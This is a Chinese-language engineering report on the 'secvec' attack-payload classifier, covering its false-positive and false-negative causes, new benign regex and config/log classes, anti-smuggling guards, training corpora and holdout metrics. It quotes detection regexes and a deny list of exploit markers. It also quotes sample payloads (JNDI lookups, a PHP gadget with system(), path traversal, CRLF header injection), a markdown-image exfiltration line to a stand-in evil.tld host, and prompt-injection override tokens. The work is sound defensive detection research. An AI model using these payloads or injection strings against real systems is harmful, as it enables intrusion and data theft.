# `secvec` 误报/漏报根因剖析、无 CWE 正则与无威胁文本块分类、训练材料扩充与重训评测报告

> 本文是早期训练的历史分析。文中各表保留当时的模型与样本口径。`wild_holdout` 此后已用于开发回归，v0.3.5 数据见 [当前评测说明](../README.md#detection-quality)。

> **基线版本**：基于历史版本 `v0.2.3`（[`9904bcc`](../edge_guard.go)，含单遍 L1d 流式 `gateDB`、`AnalyzeDocumentTopN` 与 `EdgeGuard` 防 DDoS IP 隔离器）构建并完成全量 5 个内置 `.svmodel` 模型确定性重训练。

---

## 1. 误报（False Positive）与漏报（False Negative）根因剖析及工程危害

### 1.1 误报（FP）的五大核心技术根因

在真实企业网关、WAF 控制台、日志回放管道与边缘异步初筛节点中，安全向量分类器产生误报的根本原因并非“随机噪声”，而是**高危攻击原语在防御/运维/研发合法文本中的结构性同构碰撞**：

1. **防御规则与正则表达式文本的“原语镜像碰撞”（Rule & Regex Mirror Collision）**：
   - **触发机理**：客户或安全运营人员在后台提交自定义校验正则、OWASP CRS `SecRule`、Suricata/Snort 规则、YARA 签名或 Nuclei/YAML 匹配器时，规则文本字面必然包含被检测目标本身的高危子串——例如 `(?i)\b(?:union\s+all\s+select|information_schema|pg_sleep\s*\()`、`/<script\b[^>]*>/gi`、`content:"${jndi:"; pcre:"/\$\{jndi:(?:ldap|rmi):\/\//Ui"`、`(?:\.\.\/)+etc\/passwd`。
   - **特征空间表现**：单遍 Ragel 算子自动机在扫描上述规则文本时，会真实命中 `CatSQLVerb`、`CatMarkupTag`、`CatTemplateJNDI`、`CatDeserGadget` 等底层算子链；若缺乏外层正则/规则语法配平校验与原语阻尼，模型会将其直接推向 `AtkSQLi` (`CWE-89`)、`AtkXSS` (`CWE-79`)、`AtkJNDI` (`CWE-917`) 等高置信度（`T3_High` / `T4_Critical`）攻击判决。
2. **运维配置文件、结构化日志与 CLI 状态文本块的内网地址/关键字碰撞（Config / Log / Ops Block Collision）**：
   - **触发机理**：生产环境传输的 INI/TOML/YAML、`nginx.conf`、`redis.conf`、`haproxy.cfg`、`systemd` 单元文件、结构化应用日志（ISO-8601、`logfmt`、Logrus、Syslog、Nginx/Envoy 访问日志）以及 `docker ps` / `kubectl get pods` / `netstat` 状态表文本块中，高频出现：
     - 本地回环与私网上游地址（`host = 127.0.0.1`、`bind 127.0.0.1 ::1`、`server 10.10.4.21:8000`）$\rightarrow$ 碰撞 `opSSRFTarget`（误报 `AtkSSRF` / `CWE-918`）；
     - 多行 HTTP 访问日志中的换行符 + 协议头字面量（`"GET /api/v2/items HTTP/1.1" 200\n...` 或 `Location:` 配置项）$\rightarrow$ URL 编码后出现 `%0A` + `HTTP/1.1 `，碰撞 `opCRLF` + `opCRLFHdr`（误报 `AtkCRLF` / `CWE-113`）；
     - 数据库连接池与分片参数名（`select_timeout_ms = 3000`、`shard=union-east-2`、`logging.level.org.hibernate.SQL=WARN`）$\rightarrow$ 碰撞 SQL/WebShell 弱原语。
3. **HTTP 传输封装层转义差异（JSON 叶子转义保留与 URL `%XX` 符号膨胀）**：
   - **JSON 叶子转义保留**：`DissectHTTP` 的零拷贝 JSON 扫描器保留了字符串字面转义（`\\n`、`\\"`、`\\\\`）。当多行配置块或正则通过 `application/json` 提交（如 `{"node_config":"[database]\\nhost = 127.0.0.1\\nport = 5432"}`）时，原始切片不含 `0x0a` 换行字节，若文本块识别器仅按裸 `\n` 切行，将导致抑制器失效并瞬间触发 `AtkSSRF` 误报。
   - **URL 编码符号率虚高**：短自然语句经百分号编码后（如 `"the%20files%20%28yep%29"`），原始 `%` 字符占比高达 `17.4%`（超过裸文本 `DimSymbolDensity < 0.14` 门槛），导致解码后本应干净的自然短语漏失 `suppress_prose`。
4. **前端压缩混淆包（`.min.js`）中的语法高亮词法表**：
   - 在 `wild_holdout` 的 `542` 个生产 `.min.js` 包中，残余的极少数误报（`5/542`，如 `codemirror/mode/shell.min.js` 与 `docker.min.js`）内部硬编码了完整的 Shell 子命令替换测试样例 `$(echo a$)` 与 `$env:PATH`。
5. **非标准围栏的安全技术文章片段**：
   - 部分安全博客未使用 ```` ``` ```` 或 `<pre><code>` 包裹攻击复现语句，而是直接写在 Markdown 引用块 `> ...` 或正文中，在分段扫描中呈现与非围栏夹带攻击相似的局部特征。

### 1.2 误报导致的四大严重工程与业务问题

| 受影响层面 | 误报引发的具体故障与后果 |
| --- | --- |
| **1. 安全与运维管理面“自锁死”（Self-Blocking）** | 安全管理员通过控制台 API 下发自定义 WAF 正则、导入 Suricata/YARA 规则库，或运维平台推送 `nginx.conf` / `redis.conf` 配置模板时被网关自身判定为高危注入攻击，导致策略无法下发、工单回放失败。 |
| **2. 边缘节点（`EdgeGuard`）单 IP 评分污染与误隔离** | 在边缘多请求累计触发架构中，Log Shipper（Vector / Filebeat / OTLP）、配置中心同步节点或研发后台在单时间窗内连续发送数条含 `127.0.0.1`、`SELECT`、`<script` 的日志或规则，会跨多个 CWE 迅速击穿 `FlagScoreThreshold (8.0)`，导致合法基础设施 IP 被误隔离并产生虚假的 Top-10 攻击现场回传。 |
| **3. SOC 高优告警池信噪比崩塌（Alert Fatigue）** | 防御规则文本往往同时包含多个高危关键字（如一条 CRS SQLi 正则同时包含 `union select`、`information_schema`、`pg_sleep`），一旦误报便直接落入 `T3_High` / `T4_Critical`（`>= 0.80`），严重干扰高可信分诊梯队。 |
| **4. 增量后训练与自动聚类投毒（Feedback Poisoning）** | 若未建立显式的“无 CWE 正则/配置文本块”正常锚点类，无监督聚类（`ClusterAndTag2x`）与增量学习（`LearnIncrementalSlice`）会将高频出现的规则/日志簇与真实攻击簇混杂，回流重训后引发大面积级联误报。 |

---

### 1.3 漏报（FN）的五大核心技术根因

通过对完全未参与训练的 `wild_holdout`（`1,709` 条真实 GitHub / OWASP CRS / CVE 攻击向量）进行白盒维度逐条审计，漏报主要源自以下五类机理：

1. **无序列化魔数的纯类名 / Gadget 枚举载荷（Headless Deserialization Gadgets）**：
   - 在 `v0.2.3` 基线中，`AtkDeserialization` 召回率仅为 `15.79% (3/19)`。根因在于 OWASP CRS `944130` 等真实规则回归集中存在大量不含 `rO0AB`、`0xACED` 或 `"@type"` 包装的裸 Java Gadget 类名探测（如 `java.io.FileOutputStream`、`java.io.RandomAccessFile`、`java.lang.ProcessBuilder`、`org.codehaus.groovy`）。补齐高危 I/O 与反射执行 Gadget 算子链及 OOD 训练样本后，召回率跃升至 **`68.42% (13/19)`**；剩余 `6` 条为 `java.lang.Object`、`java.lang.Class`、`java.io.StringReader` 等基础 JDK 类名（若在单字符串层强判为攻击，会导致一切正常 Java 堆栈与工程源码误报）。
2. **纯自然语言语义型 Prompt Injection / 角色扮演越狱**：
   - 如 `wild-0889` (`"### Story Generation"`) 或讨论式越狱引导语，不含任何代码逃逸符或显式指令覆盖词元（`ignore previous`、`<|im_start|>`、`system prompt`），在词法统计上与正常英文文档 100% 重叠并触发 `suppress_prose`。
3. **极短单字符 / 模糊测试微探针（`<= 7B` Micro-Probes）**：
   - 如 `SecLists` 字典中的孤立词 `"like"` (`4B`)、`"(||6)"` (`5B`)、`"%5C/"` (`4B`)、`"&#x03C;"` (`7B`)。单请求缺乏前后算子链转移（`MaxChainDepth < 0.5`），强行拉高短串敏感度会直接破坏正常短表单参数（如排序词、缩写令牌）的零误报底线。
4. **解析器歧义变形与罕见宿主函数（Parser Differential & Exotic Functions）**：
   - 例如缺失 `%` 号的畸形目录穿越 `..2f..2f..2fetc2fpasswd`、隐藏点文件 `/.rhosts`、单斜杠前缀编码换行 CRLF `/%0D%0ASet-Cookie:...`、多进制混淆无路径开放重定向 `http:whitelisted.tld@0xd8.0x3a.0xd6.0xce` 以及罕见 PHP 函数 `posix_getpwuid(...)`。
5. **复合载荷跨家族抢票与多分类温度稀释（Cross-Family Competition & Softmax Denominator Dilution）**：
   - **跨家族抢票**：如 PHP 反序列化 Gadget `O:11:"GuzzleGadget":1:{...<?php system($_GET[0]);?>}` 同时激活反序列化与 WebShell 原语；当 `O:11:"`（两位长度类名）未纳入 `opDeserPHPPy` 时会被 WebShell 抢票或降权。
   - **多分类温度稀释**：在 `0.72 * MLP + 0.28 * Proto` 混合打分器中，当内置类别数从 `25` 扩展到 `27+` 时，固定原型温度 `ProtoTemp = 0.11` 的分母累加项增加，会导致标准攻击的融合置信度从 `0.81` 微降至 `0.79`（从 `T3_High` 掉入 `T2_Review`），进而延迟 `EdgeGuard` 的跨 CWE 累计隔离触发。

### 1.4 漏报导致的四大安全隐患

1. **单包高危利用（One-Shot RCE / SSRF）穿透边缘触发器**：反序列化、JNDI 与云元数据 SSRF 往往无需高频爆破即可单包得手，单请求漏报将使边缘节点错失拦截与上报窗口。
2. **单 IP Top-10 攻击现场证据链断裂**：边缘证据缓存按单请求风险分保留 Top-10 报文；若关键反序列化或 CRLF 首包漏报得 0 分，会被后续普通扫描包挤出缓存，导致中心端缺失核心利用载荷。
3. **“正则/配置外壳”白名单夹带绕过风险（Wrapper Smuggling Bypass）**：若分类器仅凭 `^...$`、`/pattern/i` 或 `[section]\nkey=val` 外观就无条件归入无威胁类，攻击者可将 SQLi/XSS/JNDI 封装在正则锚点或配置块中绕过检测。
4. **CWE 家族漂移影响虚拟补丁与自动编排策略**：跨家族抢票会使下游按 CWE 绑定的响应剧本（如仅针对 `CWE-502` 开启流量录制）失效。

---

## 2. 无 CWE“正则/规则文本”与“无威胁配置/日志文本块”分类架构设计

为彻底解决上述误报并赋予下游策略引擎精确的语义分流能力，本次在 [`taxonomy.go`](../taxonomy.go) 中正式新增两个**无 CWE（`IsAttack == false`、`CWE == ""`、`AttackID == ""`、`Severity == 0`、`Tier == T0_Benign`）**的一等公民正常载荷类别：

- **`BenignRegexRule`（`正则表达式或安全规则文本`）**：覆盖 JSON-Schema / OpenAPI / 表单校验正则（锚定 `^...$`、非锚定 `(?i)...`、环视断言 `(?<=...)`、命名捕获 `(?P<name>...)`、JS `/pattern/gimsuy` 字面量），以及**内含高危攻击关键字**的 OWASP CRS 防御正则、ModSecurity `SecRule`、Suricata/Snort 规则、YARA 规则与 YAML/Nuclei 正则匹配块。
- **`BenignConfigLog`（`正常配置与日志文本块`）**：覆盖 INI / TOML / YAML / Properties / `nginx.conf` / `redis.conf` / `haproxy.cfg` / `systemd` / `robots.txt` 多行配置块、结构化应用与访问日志（ISO-8601、`logfmt`、Logrus `time="..."`、Syslog、Nginx/Envoy 访问日志），以及 `docker ps` / `kubectl get pods` / `ps` / `netstat` CLI 状态表与节点健康摘要文本块。

### 2.1 关键架构洞察：为什么必须在白盒维度构建正交锚点？

在 `secvec` v2.2+ 架构中（见 [`model.go`](../model.go) `prepareMLPInputInto`），为了杜绝黑盒哈希碰撞误报，`SpacePayload` 的监督 MLP **只读取 60 维白盒特征（`[0..39]`、`[64..83]`）与 8 维灰盒转移频谱（`[40..47]`），而将全部 `InterpOpaque` N-gram 指纹列严格置零**（`InterpOpaque` 仅用于原型余弦匹配与无监督聚类）。

因此，在不改动 [`dims.go`](../dims.go) 任何既有 256 维编号与 `TestDimensionDocSync` 契约的前提下，我们在 [`payload_embed.go`](../payload_embed.go) 中为四个相邻正常结构/文本锚点设计了**严格无重叠的白盒几何坐标**：

| 正常无 CWE 类别 | `structured_like` (`d[5]`) | `escape_density` (`d[19]`) | `weird_whitespace` (`d[20]`) | `natural_text_like` (`d[7]`) | `suppress_prose` (`d[76]`) | `suppress_clean_struct` (`d[81]`) | 攻击原语阻尼策略 |
| --- | :---: | :---: | :---: | :---: | :---: | :---: | --- |
| **`BenignStructured`**（纯净 JSON/XML/GraphQL/KV） | **`>= 0.85`** | `< 0.20` | `< 0.15` | `< 0.30` | `0.00` | **`0.90`**（JWT 为 `0.95`） | 零攻击原语才可触发 |
| **`BenignRegexRule`**（正则与 WAF/IDS/YARA 规则） | **`0.52`** | **`>= 0.80`** | `*= 0.25` | `*= 0.18` | `0.00` | **`0.98`** | 经语法配平与反夹带校验后，`d[24..39, 64..75] *= 0.08` |
| **`BenignConfigLog`**（多行配置/结构化日志/CLI 表） | **`0.68`** | `<= 0.18` | **`[0.34, 0.44]`** | **`[0.38, 0.50]`** | **`0.64`** | **`0.74`** | 无高置信利用链且通过反夹带校验后，`d[24..39, 64..75] *= 0.10` |
| **`BenignNaturalText`**（中英文自然语句/工单对话） | `0.00` | `< 0.10` | `< 0.15` | **`>= 0.68`** | **`0.94`** | `0.00` | 无逃逸原语及引号失衡（支持 URL 解码后干净短散文抑制） |

同时支持通过零堆分配栈缓冲（`[4096]byte` `unescapeJSONLeafBytes`）自动穿透 HTTP `application/json` 叶子字符串中的 `\\n`、`\\"`、`\\\\` 转义（遇 `\x` / `\u` 混淆转义立即中止），确保无论通过裸载荷、`x-www-form-urlencoded` 还是 `application/json` 提交正则与多行配置，特征向量完全一致且保持 **`0 allocs/op`**。

### 2.2 双层抗夹带护栏（Anti-Smuggling Guardrails）

为彻底封堵“用正则锚点或配置块包裹真实攻击载荷”的对抗绕过：

1. **正则/规则层反夹带（`detectBenignRegexOrRuleText`）**：
   - **词法状态机配平验证**：单遍追踪转义态 `\`、字符类 `[...]`（校验区间与元字符）、括号组深度 `(...)` 与数值量词 `{m,n}`；任何括号/字符类未闭合、非法 `{...}`（如 `${lower:j}`）或奇数未配平单引号 `'`（如 `^1' UNION SELECT...$`）直接拒绝；
   - **伪正则剥离**：拒绝含裸 `../` / `..\`、SQL 注释 `-- ` / `/**/` / `/*!`、NoSQL 操作符 `[$ne]` / `[$regex]`、Windows 路径词伪转义（`\windows`、`\wwwroot`、`\boot.ini`）、顶层空格管道 `cmd | cmd` 以及仅含转义斜杠而无真实正则算子的开放重定向路径（如 `/\/google.com/`）；
   - **防御规则结构验证**：Suricata 规则强制校验协议头与 `(msg:...; sid:...;)` 分号键值对且禁止头内 `$(` / `;` / `` ` ``；ModSecurity `SecRule` 严格区分首个引号前的目标变量分隔符 `ARGS|ARGS_NAMES` 与引号外的非法管道/分号；YARA 规则校验 `strings:` + `condition:` 大括号配平。
2. **配置/日志文本块反夹带（`detectBenignConfigOrLogBlock` + `hasHighConfExploitChain`）**：
   - **黑名单高危子串直拒**：一旦文本块出现 `union select`、`' or 1=1`、`<script`、`onerror=`、`../`、`/etc/passwd`、`${jndi:`、`{{`、`<!entity`、`<?php`、`169.254.169.254`、`%0d%0aset-cookie:`、反引号 `` ` `` 或 `$(` 等真实利用标记，立即返回 `0`；
   - **高置信算子链熔断**：当单遍 Ragel 引擎已确认高置信多算子攻击链（`hasHighConfExploitChain == true`）时，禁止 `cfgLogScore` 触发阻尼，确保日志行或配置项中夹带的注入（如 `user = admin' UNION ALL SELECT...` 或 `user="${jndi:ldap://...}"`）100% 暴露并告警；
   - **Markdown 文档边界保护**：排除 `# ` 标题段落与 `- **` 加粗列表项，确保 `5KB ~ 48KB` 技术长文中的非围栏夹带攻击（Needle-in-a-Haystack）不被误判为 YAML 配置。

---

## 3. 训练材料补充清单（本次已落地 + 后续持续建设规范）

### 3.1 本次 PR 已补充并纳入重训的六大类语料

本次在 [`corpus.go`](../corpus.go)、[`examples/datasets/external_ood_train.jsonl`](../examples/datasets/external_ood_train.jsonl) 与 [`compiled_rules.go`](../compiled_rules.go) 中严格按**零 Holdout / 零 `wild_holdout` 泄漏**原则（所有新增样本与 `wild_github_benchmark.jsonl` 全量 11,033 条记录做精确集合去重校验）扩充了以下训练材料，使总活跃训练+验证套件达到 **7,543 条**（Payload 训练集 **4,558 条**、零模板重叠 Holdout **649 条**）：

1. **业务校验与词法解析正则表达式语料（`BenignRegexRule`）**：
   - Email、E.164 手机号、UUIDv1-v5、IPv4/IPv6 CIDR、SemVer、JWT 结构、AWS ARN、Bcrypt/Argon2 哈希格式、信用卡号、中国手机号/身份证格式、ISO-8601 时间戳、HTTP 路由正则、环视密码复杂度断言、命名捕获组 `(?P<name>...)` 与 JS `/.../gimsuy` 正则字面量（含裸文本、`/pattern/i`、`pattern: '...'`、HTTP JSON Body、Browser Query、CLI Form 401 等多态视图）。
2. **含高危攻击关键字的 WAF / IDS / YARA 防御规则硬负例（`BenignRegexRule`，`IsHardNegative=true`）**：
   - 覆盖 SQLi（`union select` / `pg_sleep` / `information_schema`）、XSS（`<script>` / `onerror=` / `javascript:`）、CMDi（`cmd.exe` / `powershell` / `/bin/bash`）、LFI（`../etc/passwd` / `win.ini`）、Log4Shell（`${jndi:ldap://`）、SSTI（`__class__`）、XXE（`<!ENTITY SYSTEM`）、Java/PHP 反序列化（`rO0AB` / `O:\d+:"` / `"@type"`）、NoSQLi（`$ne` / `$regex`）的 OWASP CRS 防御正则、Suricata/Snort `alert/drop/reject` 规则、ModSecurity `SecRule`、YARA 规则及 YAML/FireTpl `matchers` 片段（共 **29 组核心种子 × 5 视图 + 95 条零重叠 OOD 样本**）。
3. **多格式运维配置块、结构化日志与 CLI 诊断文本块（`BenignConfigLog`）**：
   - 含 `127.0.0.1`、`::1`、`10.x.x.x`、`select_timeout`、`HTTP/1.1` 的 INI/TOML、YAML 微服务配置、`nginx.conf`、`redis.conf`、`haproxy.cfg`、`systemd` 单元、`robots.txt`、`security.txt`、ISO-8601 / `logfmt` / Logrus / Syslog / Nginx & Envoy HTTP 访问日志、`kubectl get pods` / `docker ps` / ASCII 统计框表与节点运行状态摘要（共 **28 组核心种子 × 5 视图 + 95 条零重叠 OOD 样本**）。
4. **纯净结构化数据去噪提纯（`BenignStructured`）**：
   - 将原先混在 `BenignStructured` 中的 2 条正则种子迁移至专属类 `BenignRegexRule`，使 `BenignStructured` 100% 聚焦配平 JSON / GraphQL / XML / URL-KV，消除类内原型双峰分裂。
5. **高漏报攻击家族原语与类先验均衡补强**：
   - **Java / PHP 反序列化（`AtkDeserialization`）**：新增 `java.io.FileInputStream/FileOutputStream/RandomAccessFile/ObjectInput/PipedInputStream`、`java.lang.ProcessBuilder/UnixProcess`、`com.mchange.v2.c3p0`、`org.codehaus.groovy`、`org.hibernate.engine`、`O:10:"`..`O:12:"` 算子及跨家族消歧（防止内嵌 `<?php system(...)` 的 PHP Gadget 被 WebShell 抢票）；
   - **畸形路径穿越与 CRLF / 短 Shell / SSTI / Prompt Injection**：补齐无 `%` 变形 `..2f` / `..5c` / `etc2fpasswd`、`/.rhosts`、`hex_decode(`、首尾裸 `\nid` / `%0Aid` 短探针，并将 `AtkPromptInjection` 核心种子扩充至 16 组以均衡 27 分类先验权重。
6. **多分类原型温度自适应缩放（`trainer.go`）**：
   - 当分类数 $C > 25$ 时，按 $\tau_p(C) = 0.11 \cdot \frac{\ln 14}{\ln C}$ 自动微调原型温度（27 类下 $\tau_p \approx 0.088$），消除分类体系扩容带来的 Softmax 分母稀释，保持 `T3_High (>=0.80)` 与 `EdgeGuard` 累计风险分阈值恒定。

### 3.2 面向客户场景后续建议持续补充的训练材料清单

在后续客户定制化迭代中，建议按以下清单持续采集正负样本对：

| 优先级 | 建议补充的语料类型 | 预期解决的误报 / 漏报痛点 | 标注与入库规范 |
| :---: | --- | --- | --- |
| **P0** | **更多行业专有 DSL / 搜索引擎查询语法（Elasticsearch QueryDSL、PromQL、LogQL、Splunk SPL、卢卡斯过滤表达式）** | 运维监控面板发送 `rate(http_requests_total{code=~"5.."}[5m])` 或 Splunk `| stats count by host | where ...` 含管道符 `|` 与正则 `=~` 易误判为 `AtkCMDi` | 归入 `BenignRegexRule` 或 `BenignConfigLog`，标记 `IsHardNegative=true` |
| **P0** | **GraphQL Schema SDL 定义文本与 SQL 建表/迁移脚本（Flyway / Prisma / Liquibase Migration DDL）** | 研发管理后台同步含 `DROP INDEX`、`ALTER TABLE`、`type Mutation` 的多行迁移文本 | 确保语法抑制器校验无拼接永真式后归入 `BenignCodeJS` |
| **P1** | **序列化框架新型 Gadget 与二进制协议文本编码（Kryo、Hessian、Hessian2、.NET `BinaryFormatter` `AAEAAAD/////`、Jackson 多态类名）** | 进一步提升无 `rO0AB` 魔数的异构反序列化检出率 | 提取大于 3 字节确定性前缀加入 `opDeserJava` 并补充 `AtkDeserialization` 样本 |
| **P1** | **多语种 / 行业化 LLM 间接提示词注入（Indirect Prompt Injection in RAG / Tool Output / Markdown Image Exfiltration）** | 缓解当前 `AtkPromptInjection` 在软性越狱与 RAG 文档投毒场景的漏报 | 补充 `![img](https://evil.tld/steal?q=...)` 外带型与工具劫持型正样本，同时配对正常 AI 客服提示词模板作为难负例 |
| **P2** | **云原生与内网网关常见自定义 Header（Envoy `x-envoy-*`、Istio、AWS SigV4 `Authorization`、gRPC-Web Base64 帧）** | 防止复杂签名串或 Base64 帧内巧合字节碰撞编码逃逸维度 | 通过 `DissectHTTP` 提取真实 Header 参数位置（`param_loc_code=0.8`）加入训练集 |
| **P2** | **每个新增正常抑制器的“最小编辑距离对抗夹带对”（Contrastive Smuggling Pairs）** | 防止新增白名单特征被攻击者当作免检外壳利用 | 每加 10 条正常正则/配置样本，必须同步在单测中加入至少 5 条在外壳内注入真实 SQLi/XSS/CMDi/JNDI 的对抗正样本 |

---

## 4. 基于测试结果的七条训练与边缘后训练（Post-Training）建议

1. **严守“白盒特征激活一致性门禁”（Feature-Label Hygiene Gate）再启动 Focal 训练**：
   - **实证教训**：在本次实验早期，ModSecurity `SecRule REQUEST_COOKIES|ARGS "@rx (?i:union\s+select)"` 因首引号前的变量分隔符 `|` 未被规则识别器豁免，导致该样本以**未阻尼的 `Dim2xSubSQLUnion=1.0`** 状态被标为 `BenignRegexRule`（且享 `3.2x` Hard-Negative Focal 梯度权重），直接导致 MLP 对真实 `UNION SELECT` 的置信度下降约 `9%`。
   - **建议**：所有 `IsHardNegative=true` 的正常样本在送入 `secvec.Train()` 前，必须断言其对应的白盒抑制器（`Dim2xSuppress* >= 0.65`）已成功激活且 `Dim2xMultiPrimConfirm <= 0.40`（参见 [`cmd/secvec-gen/main.go`](../cmd/secvec-gen/main.go) 中的卫生过滤逻辑）。
2. **多传输通道视图联合扩增（Raw + URL-Query + HTTP-JSON-Escaped + CLI-401）**：
   - 切勿仅使用裸字符串训练 Payload 模型。同一条正则或配置块在生产流量中可能以裸 Body、URL 编码 Query（空格变 `+`、换行变 `%0A`）或 JSON 字符串字段（换行保留为字面 `\n`、反斜杠翻倍为 `\\`）出现。训练语料扩增必须同时覆盖这四种传输形态，并配对 `python-requests` + `401 Unauthorized` 响应上下文，防止模型学出“非浏览器 UA = 攻击”的捷径偏差。
3. **坚持“单载荷语义边界”与“边缘多请求 IP 聚合（`EdgeGuard`）”分层协同，切勿强训 `<=7B` 孤立短词**：
   - `wild_holdout` 审计表明，剩余漏报中有相当比例是 `like`、`java.lang.Object`、`printf(foo)`、`%5C/` 等极短或通用词元。**严禁为了刷高单包召回率将这些通用短词硬塞入正样本重训**——否则会导致正常搜索框与代码片段误报激增。此类探针在真实攻击中必然伴随同 IP 高频参数变异与大量 `4xx/500` 响应，应交由 `EdgeGuard` 滑动窗口累计分或 `256d WireHighFreqFuzzer` 层秒级捕获。
4. **新增自定义类别时启用多分类 `ProtoTemp` 对数校准**：
   - 当业务通过重训或增量学习将类别数扩展到 30+ 类时，保持对数温度缩放 $\tau_p(C) = 0.11 \cdot \ln(14)/\ln(C)$，确保下游依赖固定阈值（`0.80 T3_High`、`0.90 T4_Critical`）的网关告警与边缘上报水位无需人工重新调参。
5. **边缘节点实时后训练（Edge Post-Training）应采用“边缘异步聚类上报 + 中心审核增量编译 + 热下发 `.svmodel`”架构，禁止边缘盲目自学习**：
   - `secvec` 的单模型体积仅 **`~82 KB`**（全套 5 模型合计 **`287.7 KB`**），全量重训耗时仅 **`~25 秒`**，增量原型吸收 [`LearnIncrementalSlice`](../trainer.go) 耗时 **`< 1 ms`**。
   - **推荐闭环**：边缘节点保持只读确定性推理（`PredictFast2x` `0 allocs/op`），将低置信可疑流量（`T2_Review` 或 `IsOOD=true`）的 `128B SQ8` 量化向量梗概与闲时 Top-10 证据回传中心服务器；中心端执行 `ClusterAndTag2x` 自动聚簇，经安全专家/规则引擎确认无误报投毒后，调用 `LearnIncrementalSlice` 或每日定时 `secvec-gen` 生成带 SHA-256 校验的新 `.svmodel` 热推送至所有边缘节点原子切换指针。
6. **大文本与高密对抗流量统一走 `AnalyzeDocumentTopN` + `EdgeGuard`**：
   - 保持 `TopN=3` 饱和截断与 `64` 分片固定内存 IP 隔离，既能保证 `5KB ~ 48KB` 长文档夹带检出率（`96.0% ~ 97.0%` 偏移定位），又能免疫 `64KB` 子链洪泛算力放大攻击（稳定 `> 740 ~ 1,100+ Mbps`）。
7. **上线前强制执行“三合一”回归门禁**：
   - 每次补充训练材料后，必须同时通过：(a) 零模板重叠 Holdout（`AllMacroF1 >= 0.98` 且 `HardNegFPR < 0.5%`）；(b) `3,554` 条 `wild_holdout` 盲测（`Wild Benign FPR <= 0.5%`）；(c) 正则/配置文本块与对抗夹带回归集（`TestBenignRegexAndTextBlockClassificationAndAntiSmuggling` `100%` 通过）。

---

## 5. 全量训练与评测结果大全

### 5.1 全栈 8 个模型维度层级 Holdout 泛化评测总表

训练集与 Holdout 按种子模板 `idx % 4 == 3` 严格隔离（**零模板重叠**），Payload 空间已扩展至 **27 类**（16 类有 CWE 攻击 + 11 类无 CWE 正常形态锚点，Holdout `N = 649`，其中正常样本 `240` 条、高迷惑难负例 `130` 条）：

| 评测模型与维度层级 | 类别数 | 训练样本数 | Holdout 样本数 | 总体准确率 (Acc) | 全类 Macro-F1 | 攻击类 Macro-F1 | 正常样本误报率 (Benign FPR) | 高迷惑难负例误报率 (Hard-Neg FPR) | `.svmodel` 体积 |
| --- | :---: | :---: | :---: | :---: | :---: | :---: | :---: | :---: | :---: |
| **`Standalone PVec (64d)`（独立 64 维边缘模型）** | 27 | 4,558 | 649 | **97.84%** *(v0.2.3: 95.95%)* | **0.9744** *(+0.0208)* | **0.9741** *(+0.0253)* | **0.00%** (0/240) | **0.00%** (0/130) | — |
| **`Matryoshka PVec2x (128d)`（默认内置 `payload.svmodel`）** | 27 | 4,558 | 649 | **98.77%** | **0.9877** | **0.9805** | **0.00%** (0/240) | **0.00%** (0/130) | **82,161 B** |
| **`m128.Downgrade(64d)`（128d 无损裁剪至 64d）** | 27 | — | 649 | **98.00%** *(v0.2.3: 97.10%)* | **0.9780** *(+0.0144)* | **0.9714** *(+0.0054)* | **0.00%** (0/240) | **0.00%** (0/130) | — |
| **`Full-Stack PVec4x (256d)`（全栈 256 维载荷模型）** | 27 | 4,558 | 649 | **99.54%** | **0.9955** | **0.9936** | **0.00%** (0/240) | **0.00%** (0/130) | — |
| **`HTTP RequestClass (128d)`（`request.svmodel`）** | 8 | 1,500 | 500 | **100.00%** | **1.0000** | **1.0000** | **0.00%** (0/420) | — | **41,385 B** |
| **`HTTP ResponseClass (128d)`（`response.svmodel`）** | 9 | 750 | 250 | **100.00%** | **1.0000** | **1.0000** | **0.00%** (0/190) | — | **42,297 B** |
| **`HTTP TrafficClass (128d)`（`traffic.svmodel`）** | 8 | 750 | 250 | **100.00%** | **1.0000** | **1.0000** | **0.00%** (0/120) | — | **42,399 B** |
| **`Transport WireClass (256d)`（`wire.svmodel`）** | 9 | 252 | 84 | **100.00%** | **1.0000** | **1.0000** | **0.00%** (0/36) | **0.00%** (0/36) | **86,408 B** |

> **亮点**：在新增 `70` 条高难度正则/WAF 规则与多行配置/日志 Holdout 样本后，**全部四个维度层级（`64d`、`128d`、`Downgrade(64d)`、`256d`）的正常误报率与难负例误报率均保持 `0.00% (0/240, 0/130)`**，且 `64d` 与 `Downgrade(64d)` 的全类准确率较 `v0.2.3` 分别提升 **`+1.89%`** 与 **`+0.90%`**。

---

### 5.2 默认内置模型 `DefaultPayloadModel (128d)` 全部 27 类逐类 Holdout 精度明细（`N = 649`）

| 类别标签 (`Label`) | 类型 | CWE 映射 | 精确率 (Precision) | 召回率 (Recall) | F1-Score | TP | FP | FN |
| --- | :---: | :---: | :---: | :---: | :---: | :---: | :---: | :---: |
| **`BenignRegexRule` *(新增)*** | **benign** | *(无 CWE)* | **100.00%** | **100.00%** | **1.0000** | **35** | **0** | **0** |
| **`BenignConfigLog` *(新增)*** | **benign** | *(无 CWE)* | **100.00%** | **100.00%** | **1.0000** | **35** | **0** | **0** |
| `BenignCodeJS` | benign | *(无 CWE)* | **100.00%** | **100.00%** | **1.0000** | 20 | 0 | 0 |
| `BenignMarkupDoc` | benign | *(无 CWE)* | **100.00%** | **100.00%** | **1.0000** | 15 | 0 | 0 |
| `BenignNaturalText` | benign | *(无 CWE)* | **100.00%** | **100.00%** | **1.0000** | 24 | 0 | 0 |
| `BenignStructured` | benign | *(无 CWE)* | **100.00%** | **100.00%** | **1.0000** | 15 | 0 | 0 |
| `BenignURIPath` | benign | *(无 CWE)* | **100.00%** | **100.00%** | **1.0000** | 20 | 0 | 0 |
| `BenignTokenB64` | benign | *(无 CWE)* | **100.00%** | **100.00%** | **1.0000** | 10 | 0 | 0 |
| `BenignHashUUID` | benign | *(无 CWE)* | **100.00%** | **100.00%** | **1.0000** | 18 | 0 | 0 |
| `BenignNumeric` | benign | *(无 CWE)* | **100.00%** | **100.00%** | **1.0000** | 24 | 0 | 0 |
| `BenignAlphaIdent` | benign | *(无 CWE)* | **96.00%** | **100.00%** | **0.9796** | 24 | 1 | 0 |
| `AtkAuthTamper` | attack | `CWE-287` | **100.00%** | **100.00%** | **1.0000** | 12 | 0 | 0 |
| `AtkCMDi` | attack | `CWE-78` | **100.00%** | **100.00%** | **1.0000** | 33 | 0 | 0 |
| `AtkCRLF` | attack | `CWE-113` | **100.00%** | **100.00%** | **1.0000** | 28 | 0 | 0 |
| `AtkCodeWebShell` | attack | `CWE-94` | **100.00%** | **100.00%** | **1.0000** | 18 | 0 | 0 |
